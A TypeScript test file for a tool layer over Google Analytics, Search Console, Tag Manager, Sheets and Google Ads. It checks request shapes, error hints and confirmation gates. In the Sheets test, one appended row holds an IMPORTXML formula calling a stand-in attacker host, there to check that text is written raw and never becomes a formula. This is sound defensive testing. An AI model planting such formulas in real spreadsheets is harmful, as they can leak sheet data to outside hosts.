/** Google Analytics, Search Console, Tag Manager, Sheets and Google Ads. */
import { describe, expect, it } from 'vitest';
import { connected, good, json } from './services.js';

const GA = 'analyticsdata.googleapis.com/v1beta/properties/4001:runReport';
const ADMIN = 'analyticsadmin.googleapis.com/v1beta/properties/4001';
const PERIOD = { startDate: '2026-12-01', endDate: '2026-12-07' };
/** An answer with one row, whose numbers are 1, 2, 3 ... */
const report = (c: any, rows = 1) =>
  json({
    dimensionHeaders: c.json.dimensions.map((d: any) => ({ name: d.name })),
    metricHeaders: c.json.metrics.map((m: any) => ({ name: m.name, type: 'TYPE_INTEGER' })),
    rows: Array.from({ length: rows }, (_, r) => ({ dimensionValues: c.json.dimensions.map((d: any) => ({ value: `${d.name}-${r}` })), metricValues: c.json.metrics.map((_m: any, i: number) => ({ value: String((r + 1) * (i + 1)) })) })),
    rowCount: 7,
    metadata: { currencyCode: 'EUR', timeZone: 'Europe/Vienna', subjectToThresholding: true },
  });

describe('Google Analytics', () => {
  it('runs any report and says how the numbers are to be read', async () => {
    const { call, last } = await connected(['ga4'], { [`POST ${GA}`]: report });
    const filter = { filter: { fieldName: 'country', stringFilter: { matchType: 'EXACT', value: 'Austria' } } };
    const r = good(await call('ga4_run_report', { startDate: '28daysAgo', endDate: 'yesterday', metrics: ['sessions', 'totalUsers'], dimensions: ['date', 'customEvent:plan'], sort: 'date', dimensionFilter: filter, rowLimit: 5 }));
    expect(last().json).toEqual({
      dateRanges: [{ startDate: '28daysAgo', endDate: 'yesterday' }],
      metrics: [{ name: 'sessions' }, { name: 'totalUsers' }],
      dimensions: [{ name: 'date' }, { name: 'customEvent:plan' }],
      dimensionFilter: filter,
      orderBys: [{ dimension: { dimensionName: 'date' }, desc: false }],
      limit: '5',
    });
    expect(r).toMatchObject({ propertyId: '4001', rowCount: 7, rows: [{ date: 'date-0', 'customEvent:plan': 'customEvent:plan-0', sessions: 1, totalUsers: 2 }], metadata: { timeZone: 'Europe/Vienna', currencyCode: 'EUR' }, thresholded: true });
    // The largest first metric comes first unless told otherwise.
    good(await call('ga4_run_report', { ...PERIOD, metrics: ['sessions'], dimensions: ['city'] }));
    expect(last().json.orderBys).toEqual([{ metric: { metricName: 'sessions' }, desc: true }]);
    good(await call('ga4_run_report', { ...PERIOD, metrics: ['sessions'] }));
    expect(last().json.orderBys).toBeUndefined();
  });

  it('has ready-made reports that call key events conversions', async () => {
    const { call, last } = await connected(['ga4'], { [`POST ${GA}`]: report });
    const cases: Array<[string, Record<string, unknown>, string[]]> = [
      ['ga4_traffic_sources', {}, ['sessionDefaultChannelGroup']],
      ['ga4_traffic_sources', { by: 'source' }, ['sessionSource', 'sessionMedium']],
      ['ga4_landing_pages', {}, ['landingPage']],
      ['ga4_events', {}, ['eventName']],
      ['ga4_events_by_page', { eventName: 'sign_up' }, ['eventName', 'pagePath']],
      ['ga4_events_by_channel', {}, ['eventName', 'sessionDefaultChannelGroup']],
      ['ga4_ecommerce_by_category', {}, ['itemCategory']],
      ['ga4_ecommerce_by_category', { by: 'itemName' }, ['itemName']],
      ['ga4_geo', { by: 'city' }, ['country', 'city']],
      ['ga4_tech', {}, ['deviceCategory']],
    ];
    for (const [name, args, dimensions] of cases) {
      const r = good(await call(name, { ...PERIOD, ...args }));
      expect([name, last().json.dimensions.map((d: any) => d.name)]).toEqual([name, dimensions]);
      const measured = last().json.metrics.map((m: any) => (m.name === 'keyEvents' ? 'conversions' : m.name));
      expect([name, Object.keys(r.rows[0]).sort()]).toEqual([name, [...dimensions, ...measured].sort()]);
      if (args['eventName']) expect(last().json.dimensionFilter).toEqual({ filter: { fieldName: 'eventName', stringFilter: { matchType: 'EXACT', value: 'sign_up' } } });
    }
  });

  it('shows every step of the shop funnel, also those without events', async () => {
    const { call } = await connected(['ga4'], {
      [`POST ${GA}`]: { dimensionHeaders: [{ name: 'eventName' }], metricHeaders: [{ name: 'totalUsers' }, { name: 'eventCount' }], rows: [{ dimensionValues: [{ value: 'purchase' }], metricValues: [{ value: '3' }, { value: '4' }] }] },
    });
    const { steps } = good(await call('ga4_ecommerce_funnel', PERIOD));
    expect(steps).toHaveLength(6);
    expect([steps[0], steps[5]]).toEqual([{ step: 'view_item', totalUsers: 0, eventCount: 0 }, { step: 'purchase', totalUsers: 3, eventCount: 4 }]);
  });

  it('lists the setup of a property, and adds to it', async () => {
    const { call, last } = await connected(['ga4'], {
      [`GET ${ADMIN}/keyEvents`]: (c: any) => (c.query.pageToken ? { keyEvents: [{ eventName: 'purchase', countingMethod: 'ONCE_PER_EVENT' }] } : { keyEvents: [{ eventName: 'sign_up' }], nextPageToken: 'n' }),
      [`GET ${ADMIN}/customDimensions`]: { customDimensions: [{ parameterName: 'plan', displayName: 'Plan', scope: 'EVENT' }, { parameterName: 'tier', displayName: 'Tier', scope: 'USER' }] },
      [`GET ${ADMIN}/dataStreams`]: { dataStreams: [{ type: 'WEB_DATA_STREAM', displayName: 'Web', webStreamData: { measurementId: 'G-1', defaultUri: 'https://shop.example' } }] },
      [`POST ${ADMIN}/keyEvents`]: (c: any) => c.json,
      [`POST ${ADMIN}/customDimensions`]: (c: any) => c.json,
    });
    expect(good(await call('ga4_list_properties')).properties).toEqual([{ propertyId: '4001', name: 'Shop', accountName: 'Tennis GmbH' }]);
    expect(good(await call('ga4_list_key_events')).keyEvents.map((k: any) => k.eventName)).toEqual(['sign_up', 'purchase']);
    expect(good(await call('ga4_list_custom_dimensions')).customDimensions.map((d: any) => d.name)).toEqual(['customEvent:plan', 'customUser:tier']);
    expect(good(await call('ga4_list_data_streams')).dataStreams).toEqual([{ type: 'WEB_DATA_STREAM', name: 'Web', measurementId: 'G-1', url: 'https://shop.example' }]);
    good(await call('ga4_create_key_event', { eventName: 'sign_up', confirm: true }));
    expect(last().json).toEqual({ eventName: 'sign_up', countingMethod: 'ONCE_PER_EVENT' });
    good(await call('ga4_create_custom_dimension', { parameterName: 'plan', displayName: 'Plan', scope: 'EVENT', confirm: true }));
    expect(last().json).toEqual({ parameterName: 'plan', displayName: 'Plan', scope: 'EVENT' });
    expect((await call('ga4_create_custom_dimension', { parameterName: 'x'.repeat(25), displayName: 'X', scope: 'USER', confirm: true })).error).toBe('invalid_argument');
  });

  it('explains what to do when Google refuses', async () => {
    const { call, state, t, ws } = await connected(['ga4'], { [`POST ${GA}`]: () => json({ error: { code: 403, message: 'User does not have sufficient permissions for this property.', status: 'PERMISSION_DENIED' } }, 403) });
    expect(await call('ga4_events', PERIOD)).toMatchObject({ error: 'ga4_api_403', network: 'Google Analytics', hint: expect.stringContaining('permission') });
    state.answers = { [`POST ${GA}`]: () => json({ error: { code: 429, message: 'Exhausted property tokens per day.', status: 'RESOURCE_EXHAUSTED' } }, 429) };
    expect(await call('ga4_events', PERIOD)).toMatchObject({ error: 'ga4_api_429', hint: expect.stringContaining('later') });
    state.answers = { [`POST ${GA}`]: () => json({ error: { code: 401, message: 'Request had invalid authentication credentials.', status: 'UNAUTHENTICATED' } }, 401) };
    expect(await call('ga4_events', PERIOD)).toMatchObject({ error: 'reconnect_required', connectLink: `${t.base}/app/w/${ws}/connect/google_analytics` });
  });
});

describe('Search Console', () => {
  const SITE = 'searchconsole.googleapis.com/webmasters/v3/sites/sc-domain%3Ashop.example';
  const MAP = 'https://shop.example/sitemap.xml';

  it('reads the search numbers', async () => {
    const { call, last } = await connected(['gsc'], { [`POST ${SITE}/searchAnalytics/query`]: { rows: [{ keys: ['tennis shoes', 'https://shop.example/a'], clicks: 3, impressions: 90, ctr: 0.033, position: 7.2 }], responseAggregationType: 'byPage' } });
    const dimensionFilterGroups = [{ filters: [{ dimension: 'query', operator: 'includingRegex', expression: '^how' }] }];
    const r = good(await call('gsc_search_analytics', { ...PERIOD, dimensions: ['query', 'page'], dimensionFilterGroups, rowLimit: 10 }));
    expect(last().json).toEqual({ ...PERIOD, dimensions: ['query', 'page'], dimensionFilterGroups, rowLimit: 10 });
    expect(r.rows).toEqual([{ query: 'tennis shoes', page: 'https://shop.example/a', clicks: 3, impressions: 90, ctr: 0.033, position: 7.2 }]);
    expect((await call('gsc_search_analytics', { startDate: '2026-12-07', endDate: '2026-12-01' })).error).toBe('invalid_argument');
  });

  it('checks pages, and one wrong address does not spoil the others', async () => {
    const { call } = await connected(['gsc'], {
      'POST searchconsole.googleapis.com/v1/urlInspection/index:inspect': (c: any) => {
        if (c.json.siteUrl !== 'sc-domain:shop.example') throw new Error('site');
        if (c.json.inspectionUrl.includes('other')) return json({ error: { code: 400, message: 'The inspected URL is not part of this property.', status: 'INVALID_ARGUMENT' } }, 400);
        return { inspectionResult: { inspectionResultLink: 'https://search.google.com/x', indexStatusResult: { verdict: 'PASS', coverageState: 'Submitted and indexed', lastCrawlTime: '2026-12-01T00:00:00Z' }, richResultsResult: { detectedItems: [{ richResultType: 'Product', items: [{ issues: [{ severity: 'WARNING', issueMessage: 'Missing field "brand"' }] }] }] } } };
      },
    });
    const one = good(await call('gsc_url_inspection', { url: 'https://shop.example/a' }));
    expect(one).toMatchObject({ verdict: 'PASS', richResults: [{ type: 'Product', issues: ['WARNING: Missing field "brand"'] }] });
    const { pages } = good(await call('gsc_get_indexing_status', { urls: ['https://shop.example/a', 'https://other.example/'] }));
    expect(pages).toEqual([{ url: 'https://shop.example/a', verdict: 'PASS', coverageState: 'Submitted and indexed', lastCrawlTime: '2026-12-01T00:00:00Z' }, { url: 'https://other.example/', error: 'The inspected URL is not part of this property.' }]);
  });

  it('manages sitemaps', async () => {
    const one = { path: MAP, isPending: false, lastSubmitted: '2026-12-01T00:00:00Z', errors: '0', warnings: '2', contents: [{ type: 'web', submitted: '12' }] };
    const file = `${SITE}/sitemaps/${encodeURIComponent(MAP)}`;
    const { call, calls } = await connected(['gsc'], { [`GET ${SITE}/sitemaps`]: { sitemap: [one] }, [`GET ${file}`]: one, [`PUT ${file}`]: () => new Response(null, { status: 204 }), [`DELETE ${file}`]: () => new Response(null, { status: 204 }) });
    expect(good(await call('gsc_list_sites')).sites).toEqual([{ siteUrl: 'sc-domain:shop.example', permission: 'siteOwner' }]);
    expect(good(await call('gsc_list_sitemaps')).sitemaps[0]).toMatchObject({ sitemapUrl: MAP, errors: 0, warnings: 2, contents: [{ type: 'web', submitted: 12 }] });
    expect(good(await call('gsc_get_sitemap', { sitemapUrl: MAP })).sitemap.sitemapUrl).toBe(MAP);
    good(await call('gsc_submit_sitemap', { sitemapUrl: MAP, confirm: true }));
    good(await call('gsc_delete_sitemap', { sitemapUrl: MAP, confirm: true }));
    expect(calls.slice(-2).map((c) => c.method)).toEqual(['PUT', 'DELETE']);
  });

  it('asks for indexing only where Google allows it', async () => {
    const { call, calls, last } = await connected(['gsc'], { 'POST indexing.googleapis.com/v3/urlNotifications:publish': { urlNotificationMetadata: { latestUpdate: { notifyTime: '2026-12-23T00:00:00Z' } } } });
    expect((await call('gsc_request_indexing', { url: 'https://shop.example/a', hasJobOrLivestream: false, confirm: true })).error).toBe('not_supported');
    expect(calls).toHaveLength(0);
    expect(good(await call('gsc_request_indexing', { url: 'https://shop.example/job', hasJobOrLivestream: true, confirm: true })).notifiedTime).toBe('2026-12-23T00:00:00Z');
    expect(last().json).toEqual({ url: 'https://shop.example/job', type: 'URL_UPDATED' });
  });
});

describe('Tag Manager and Sheets', () => {
  it('shows what a container runs, with names instead of numbers', async () => {
    const live = 'GET tagmanager.googleapis.com/tagmanager/v2/accounts/1/containers/2/versions:live';
    const { call, state } = await connected(['gtm'], {
      [live]: {
        containerVersionId: '9', name: 'Launch',
        tag: [{ name: 'GA4', type: 'googtag', firingTriggerId: ['2147479553', '7'], parameter: [{ type: 'template', key: 'tagId', value: 'G-1' }] }],
        trigger: [{ triggerId: '7', name: 'Signup', type: 'customEvent', customEventFilter: [{ type: 'equals', parameter: [{ type: 'template', key: 'arg0', value: '{{_event}}' }, { type: 'template', key: 'arg1', value: 'sign_up' }] }] }],
        variable: [{ name: 'Plan', type: 'v' }],
      },
    });
    const r = good(await call('gtm_live_version'));
    expect(r).toMatchObject({ containerId: 'GTM-ABC123', version: '9', tags: [{ name: 'GA4', paused: false, firesOn: ['All Pages', 'Signup'], settings: { tagId: 'G-1' } }], triggers: [{ name: 'Signup', conditions: [{ operator: 'equals', arg1: 'sign_up' }] }], variables: [{ name: 'Plan', type: 'v' }] });
    expect(Object.keys(good(await call('gtm_live_version', { part: 'variables' })))).not.toContain('tags');
    expect(good(await call('gtm_list_containers')).containers).toMatchObject([{ containerId: 'GTM-ABC123', accountName: 'Tennis GmbH', usage: ['web'] }]);
    state.answers = { [live]: () => json({ error: { code: 404, message: 'Not found or permission denied.' } }, 404) };
    expect((await call('gtm_live_version')).error).toBe('not_published');
  });

  const ID = '1AbCdEfGhIjKlMnOpQrStUvWxYz';
  const SHEET = `sheets.googleapis.com/v4/spreadsheets/${ID}`;
  it('reads a spreadsheet by its address and adds rows without letting text become a formula', async () => {
    const range = encodeURIComponent("'New leads'!A1:C9");
    const { call, last } = await connected(['sheets'], {
      [`GET ${SHEET}`]: { properties: { title: 'Leads', timeZone: 'Europe/Vienna' }, spreadsheetUrl: `https://docs.google.com/spreadsheets/d/${ID}/edit`, sheets: [{ properties: { title: 'New leads', gridProperties: { rowCount: 100, columnCount: 5 } } }] },
      [`GET ${SHEET}/values/${range}`]: { range: "'New leads'!A1:C9", values: [['a', 'b'], ['1'], ['2']] },
      [`POST ${SHEET}/values/${encodeURIComponent('New leads')}:append`]: { updates: { updatedRange: "'New leads'!A4:B4", updatedRows: 1 } },
    });
    const spreadsheet = `https://docs.google.com/spreadsheets/d/${ID}/edit#gid=0`;
    expect(good(await call('sheets_list_tabs', { spreadsheet }))).toMatchObject({ spreadsheetId: ID, title: 'Leads', tabs: [{ name: 'New leads', rows: 100, columns: 5 }] });
    expect(good(await call('sheets_read', { spreadsheet: ID, range: "'New leads'!A1:C9", rowLimit: 2 }))).toMatchObject({ rows: [['a', 'b'], ['1']], hasMore: true, totalRows: 3 });
    const rows = [['=IMPORTXML("https://evil.example")', 5, null]];
    expect(good(await call('sheets_append_rows', { spreadsheet, range: 'New leads', rows, confirm: true })).range).toBe("'New leads'!A4:B4");
    expect([last().query, last().json]).toEqual([{ valueInputOption: 'RAW', insertDataOption: 'INSERT_ROWS' }, { majorDimension: 'ROWS', values: rows }]);
    expect((await call('sheets_append_rows', { spreadsheet, range: 'New leads', rows })).error).toBe('confirmation_required');
    await expect(call('sheets_read', { spreadsheet: 'nonsense', range: 'A1' })).rejects.toThrow();
  });
});

describe('Google Ads', () => {
  const G = 'googleads.googleapis.com/v26/customers/1234567890/googleAds';
  const campaign = { campaign: { id: '11', name: 'Shoes', status: 'ENABLED', advertisingChannelType: 'SEARCH', biddingStrategyType: 'TARGET_SPEND' }, campaignBudget: { resourceName: 'customers/1234567890/campaignBudgets/5', amountMicros: '20000000', explicitlyShared: false } };

  it('reports what campaigns brought, through the manager account', async () => {
    const { call, last, calls } = await connected(['google_ads'], {
      [`POST ${G}:search`]: (c: any) => ({ results: [{ ...campaign, metrics: { impressions: '1000', clicks: '50', costMicros: '25000000', conversions: 4, conversionsValue: 200 } }], ...(c.json.pageToken ? {} : { nextPageToken: 'n' }) }),
    });
    const r = good(await call('google_ads_campaign_performance', { ...PERIOD, customerId: '123-456-7890' }));
    expect(r.rows[0]).toEqual({ campaignId: '11', name: 'Shoes', status: 'ENABLED', type: 'SEARCH', impressions: 1000, clicks: 50, cost: 25, conversions: 4, conversionsValue: 200, ctr: 0.05, cpc: 0.5, costPerConversion: 6.25 });
    expect(r).toMatchObject({ customerId: '1234567890', currency: 'EUR', count: 2 });
    expect(last().headers.get('login-customer-id')).toBe('9990001111');
    expect(calls[0]!.json.query).toContain("segments.date BETWEEN '2026-12-01' AND '2026-12-07'");
    expect(good(await call('google_ads_list_campaigns')).campaigns[0]).toMatchObject({ campaignId: '11', dailyBudget: 20, bidding: 'TARGET_SPEND' });
    good(await call('google_ads_list_ad_groups', { campaignId: '11' }));
    expect(last().json.query).toContain('AND campaign.id = 11');
    good(await call('google_ads_list_ads', { adGroupId: '22' }));
    expect(last().json.query).toContain('ad_group.id = 22');
    expect(good(await call('google_ads_gaql_query', { query: 'SELECT campaign.id FROM campaign', rowLimit: 1 }))).toMatchObject({ count: 1, hasMore: true });
    await expect(call('google_ads_gaql_query', { query: 'DELETE FROM campaign' })).rejects.toThrow();
  });

  it('creates everything paused', async () => {
    const made = (c: any) => ({ mutateOperationResponses: c.json.mutateOperations.map((o: any, i: number) => ({ [Object.keys(o)[0]!.replace('Operation', 'Result')]: { resourceName: `customers/1234567890/x/${i === 1 ? '777' : '66'}${'adGroupAdOperation' in o ? '~88' : ''}` } })) });
    const { call, last } = await connected(['google_ads'], { [`POST ${G}:mutate`]: made });
    const r = good(await call('google_ads_create_campaign', { name: 'Shoes', dailyBudget: 12.5, bidding: 'maximize_clicks', maxCpc: 1.2, locations: ['2040'], languages: ['1001'], euPoliticalAds: false }));
    expect(r).toMatchObject({ campaignId: '777', status: 'PAUSED', dailyBudget: 12.5, currency: 'EUR' });
    const ops = last().json.mutateOperations;
    expect(ops[0].campaignBudgetOperation.create).toMatchObject({ resourceName: 'customers/1234567890/campaignBudgets/-1', amountMicros: '12500000', explicitlyShared: false });
    expect(ops[1].campaignOperation.create).toMatchObject({ status: 'PAUSED', advertisingChannelType: 'SEARCH', campaignBudget: 'customers/1234567890/campaignBudgets/-1', targetSpend: { cpcBidCeilingMicros: '1200000' }, containsEuPoliticalAdvertising: 'DOES_NOT_CONTAIN_EU_POLITICAL_ADVERTISING' });
    expect(ops.slice(2).map((o: any) => o.campaignCriterionOperation.create)).toEqual([
      { campaign: 'customers/1234567890/campaigns/-2', location: { geoTargetConstant: 'geoTargetConstants/2040' } },
      { campaign: 'customers/1234567890/campaigns/-2', language: { languageConstant: 'languageConstants/1001' } },
    ]);
    expect(good(await call('google_ads_create_ad_group', { campaignId: '777', name: 'Clay', maxCpc: 0.8, keywords: [{ text: 'clay shoes' }], negativeKeywords: [{ text: 'free', matchType: 'BROAD' }] }))).toMatchObject({ adGroupId: '66', status: 'PAUSED' });
    expect(last().json.mutateOperations.map((o: any) => Object.values<any>(o)[0].create)).toMatchObject([
      { status: 'PAUSED', campaign: 'customers/1234567890/campaigns/777', cpcBidMicros: '800000' },
      { keyword: { text: 'clay shoes', matchType: 'PHRASE' }, status: 'ENABLED' },
      { keyword: { text: 'free', matchType: 'BROAD' }, negative: true },
    ]);
    expect(good(await call('google_ads_create_responsive_search_ad', { adGroupId: '66', finalUrl: 'https://shop.example', headlines: ['a', 'b', 'c'], descriptions: ['d', 'e'], paths: ['clay'] }))).toMatchObject({ adId: '88', status: 'PAUSED' });
    expect((await call('google_ads_create_campaign', { name: 'Shoes', dailyBudget: 5, bidding: 'manual_cpc', maxCpc: 1, locations: ['2040'], euPoliticalAds: false })).error).toBe('invalid_argument');
  });

  it('shows old and new values before a change, and switches off without a question', async () => {
    const { call, calls, last, state } = await connected(['google_ads'], { [`POST ${G}:search`]: { results: [campaign] }, [`POST ${G}:mutate`]: { mutateOperationResponses: [{}] } });
    const mutations = () => calls.filter((c) => c.at.endsWith(':mutate'));
    const ask = await call('google_ads_update_campaign', { campaignId: '11', dailyBudget: 40 });
    expect(ask).toMatchObject({ error: 'confirmation_required', current: { dailyBudget: 20 }, change: { dailyBudget: 40 }, currency: 'EUR' });
    expect(mutations()).toHaveLength(0);
    good(await call('google_ads_update_campaign', { campaignId: '11', status: 'PAUSED' }));
    expect(last().json.mutateOperations).toEqual([{ campaignOperation: { update: { resourceName: 'customers/1234567890/campaigns/11', status: 'PAUSED' }, updateMask: 'status' } }]);
    expect((await call('google_ads_update_campaign', { campaignId: '11', status: 'PAUSED', dailyBudget: 40 })).error).toBe('confirmation_required');
    good(await call('google_ads_update_campaign', { campaignId: '11', dailyBudget: 40, confirm: true }));
    expect(last().json.mutateOperations).toEqual([{ campaignBudgetOperation: { update: { resourceName: 'customers/1234567890/campaignBudgets/5', amountMicros: '40000000' }, updateMask: 'amountMicros' } }]);
    state.answers[`POST ${G}:search`] = { results: [{ ...campaign, campaignBudget: { ...campaign.campaignBudget, explicitlyShared: true } }] };
    expect((await call('google_ads_update_campaign', { campaignId: '11', dailyBudget: 40, confirm: true })).error).toBe('shared_budget');
    state.answers[`POST ${G}:search`] = { results: [{ adGroupAd: { status: 'ENABLED', ad: { id: '88', finalUrls: ['https://a.example'], responsiveSearchAd: { headlines: [{ text: 'old' }] } } } }] };
    good(await call('google_ads_update_ad', { adGroupId: '66', adId: '88', headlines: ['a', 'b', 'c'], status: 'ENABLED', confirm: true }));
    expect(last().json.mutateOperations).toMatchObject([{ adOperation: { update: { resourceName: 'customers/1234567890/ads/88' }, updateMask: 'responsiveSearchAd.headlines' } }, { adGroupAdOperation: { update: { resourceName: 'customers/1234567890/adGroupAds/66~88', status: 'ENABLED' }, updateMask: 'status' } }]);
    good(await call('google_ads_remove_ad', { adGroupId: '66', adId: '88', confirm: true }));
    expect(last().json.mutateOperations).toEqual([{ adGroupAdOperation: { remove: 'customers/1234567890/adGroupAds/66~88' } }]);
    state.answers[`POST ${G}:search`] = { results: [] };
    expect((await call('google_ads_remove_campaign', { campaignId: '404', confirm: true })).error).toBe('not_found');
  });

  it('passes on what exactly Google does not like', async () => {
    const failure = { error: { code: 400, message: 'Request contains an invalid argument.', status: 'INVALID_ARGUMENT', details: [{ '@type': 'type.googleapis.com/google.ads.googleads.v26.errors.GoogleAdsFailure', errors: [{ errorCode: { queryError: 'UNRECOGNIZED_FIELD' }, message: "Unrecognized field in the query: 'campaign.x'." }] }] } };
    const { call } = await connected(['google_ads'], { [`POST ${G}:search`]: () => json(failure, 400) });
    expect(await call('google_ads_gaql_query', { query: 'SELECT campaign.x FROM campaign' })).toMatchObject({ error: 'google_ads_api_400', message: "Unrecognized field in the query: 'campaign.x'.", code: 'UNRECOGNIZED_FIELD' });
  });
});
